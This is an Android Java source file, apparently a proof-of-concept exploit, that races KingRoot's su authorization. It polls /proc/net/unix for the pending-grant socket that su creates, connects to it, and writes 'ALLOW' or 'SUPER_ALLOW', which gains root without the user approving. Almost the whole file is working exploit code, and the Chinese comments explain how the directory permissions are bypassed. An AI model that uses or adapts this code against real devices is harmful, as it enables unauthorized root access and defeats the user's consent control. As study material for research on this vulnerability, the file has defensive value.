package com.kingroot.kinguser;

import android.net.LocalSocket;
import android.net.LocalSocketAddress;
import android.util.Log;

import java.io.BufferedReader;
import java.io.FileReader;
import java.io.InputStream;
import java.io.OutputStream;

/**
 * 抢答器（P53）：监视 su 的"等授权"socket，抢在 32 秒超时前回一句 ALLOW。
 *
 * 依据（2026-10-01 真机观测）：
 *   运行 `/system/xbin/su -c id` 时，/proc/net/unix 里会**新出现**一条：
 *      /dev/kinguser.req.cache/.socketXXXXXX   （LISTEN）
 *   那是 su 自己建的、等对方连上来给授权的 socket（原设计是 KingUser App 连它）。
 *   目录 /dev/kinguser.req.cache 权限是 drwxrwx--x(10003) —— 不能列目录，但能按路径穿进去；
 *   路径可以从 /proc/net/unix（全局可读）拿到。
 *
 * 所以：轮询 /proc/net/unix → 发现新 socket → connect(FILESYSTEM) → 写 ALLOW。
 */
public final class StealAuth {

    static final String TAG = "DSHSTEAL";
    private static final String PREFIX = "/dev/kinguser.req.cache/";

    private StealAuth() {
    }

    public static void watch(final int seconds) {
        new Thread(new Runnable() {
            public void run() {
                long endAt = System.currentTimeMillis() + seconds * 1000L;
                String seen = "";
                while (System.currentTimeMillis() < endAt) {
                    String path = findSocket();
                    if (path != null && !path.equals(seen)) {
                        seen = path;
                        Log.i(TAG, "发现 su 的授权 socket: " + path);
                        // 多写几遍，并两种答案都试
                        for (String ans : new String[] { "ALLOW", "SUPER_ALLOW" }) {
                            if (writeTo(path, ans)) {
                                Log.i(TAG, "已写入 " + ans + " → " + path);
                            }
                        }
                    }
                    try {
                        Thread.sleep(150);
                    } catch (Throwable ignored) {
                    }
                }
                Log.i(TAG, "监视结束（" + seconds + "s）");
            }
        }).start();
    }

    /** 从 /proc/net/unix 里找出 su 新建的那个 socket 路径 */
    private static String findSocket() {
        BufferedReader br = null;
        try {
            br = new BufferedReader(new FileReader("/proc/net/unix"));
            String line;
            while ((line = br.readLine()) != null) {
                if (line.indexOf(PREFIX) >= 0) {
                    int i = line.indexOf(PREFIX);
                    return line.substring(i).trim();
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "读 /proc/net/unix 失败: " + t);
        } finally {
            try {
                if (br != null) {
                    br.close();
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    /** 连上去写一句话，并尝试读回应 */
    private static boolean writeTo(String path, String answer) {
        LocalSocket s = new LocalSocket();
        try {
            s.connect(new LocalSocketAddress(path, LocalSocketAddress.Namespace.FILESYSTEM));
            Log.i(TAG, "已连上 " + path);
            try {
                s.setSoTimeout(1200);
            } catch (Throwable ignored) {
            }
            OutputStream out = s.getOutputStream();
            byte[] data = answer.getBytes("UTF-8");
            out.write(data);
            out.flush();
            InputStream in = s.getInputStream();
            byte[] buf = new byte[128];
            try {
                int n = in.read(buf);
                Log.i(TAG, "回应 " + (n > 0 ? new String(buf, 0, n) : ("read=" + n)));
            } catch (Throwable t) {
                Log.i(TAG, "无回应: " + t);
            }
            return true;
        } catch (Throwable t) {
            Log.w(TAG, "连接/写入失败（" + path + "）：" + t);
            return false;
        } finally {
            try {
                s.close();
            } catch (Throwable ignored) {
            }
        }
    }
}
